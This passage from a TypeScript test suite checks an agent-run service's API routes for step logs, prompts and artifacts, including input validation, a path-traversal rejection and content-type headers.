  assert.deepEqual(runs.calls.at(-1), { method: 'stepLog', args: ['run-1', 0, undefined] });

  assertError(await call('GET', '/runs/run-1/steps/x/log'), 400, /index/);
  assertError(await call('GET', '/runs/run-1/steps/-1/log'), 400, /index/);
  assertError(await call('GET', '/runs/run-1/steps/0/log?tail=0'), 400, /tail/);
  assertError(await call('GET', '/runs/run-1/steps/0/log?tail=abc'), 400, /tail/);
  assertError(await call('GET', '/runs/run-1/steps/5/log'), 404, /no step 5/);
  assertError(await call('GET', '/runs/ghost/steps/0/log'), 404, /Run ghost/);
});

test('runs: step prompt returns PromptText for agent steps only', async (t) => {
  const { call, store, runs } = await setup(t);
  await store.runs.put(
    makeRun({
      history: [
        makeRecord({ index: 0 }),
        makeRecord({ index: 1, stepId: 'review', stepName: 'Check', kind: 'script', allocationReason: 'script', status: 'running' }),
      ],
    }),
  );

  const reply = await call<PromptText>('GET', '/runs/run-1/steps/0/prompt');
  assert.equal(reply.status, 200);
  assert.deepEqual(reply.body, { runId: 'run-1', index: 0, text: '# Task\n\nprompt of run-1/0' });
  assert.deepEqual(runs.calls, [{ method: 'stepPrompt', args: ['run-1', 0] }]);

  assertError(await call('GET', '/runs/run-1/steps/1/prompt'), 404, /script step/);
  assertError(await call('GET', '/runs/run-1/steps/5/prompt'), 404, /no step 5/);
  assertError(await call('GET', '/runs/run-1/steps/x/prompt'), 400, /index/);
  assertError(await call('GET', '/runs/ghost/steps/0/prompt'), 404, /Run ghost/);
  assert.equal(runs.calls.length, 1);
});

test('runs: artifacts are served as text/plain, only when registered on the run', async (t) => {
  const { call, store, runs } = await setup(t);
  await store.runs.put(makeRun({ current: makeCurrent({ artifacts: [makeArtifact('plan.md'), makeArtifact('notes v2.md')] }) }));

  const plan = await call('GET', '/runs/run-1/artifacts/plan.md');
  assert.equal(plan.status, 200);
  assert.match(plan.type, /^text\/plain; charset=utf-8$/);
  assert.equal(plan.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(plan.text, 'contents of plan.md');
  assert.deepEqual(runs.calls.at(-1), { method: 'artifact', args: ['run-1', 'plan.md', undefined] });

  const notes = await call('GET', `/runs/run-1/artifacts/${encodeURIComponent('notes v2.md')}?tail=100`);
  assert.equal(notes.text, 'contents of notes v2.md');
  assert.deepEqual(runs.calls.at(-1), { method: 'artifact', args: ['run-1', 'notes v2.md', 100] });

  const callsBefore = runs.calls.length;
  assertError(await call('GET', '/runs/run-1/artifacts/missing.md'), 404, /no artifact "missing\.md"/);
  assertError(await call('GET', `/runs/run-1/artifacts/${encodeURIComponent('../plan.md')}`), 404, /no artifact/);
  assertError(await call('GET', '/runs/run-1/artifacts/plan.md?tail=0'), 400, /tail/);
  assertError(await call('GET', '/runs/ghost/artifacts/plan.md'), 404, /Run ghost/);
  assert.equal(runs.calls.length, callsBefore);
});

// ---------------------------------------------------------------------------
// Plumbing
// ---------------------------------------------------------------------------

test('plumbing: malformed JSON and unknown routes return JSON errors', async (t) => {
  const { call } = await setup(t);
  assertError(await call('POST', '/contexts', undefined, '{"name": '), 400);
  assertError(await call('GET', '/nope'), 404, /No route for GET \/api\/nope/);
});
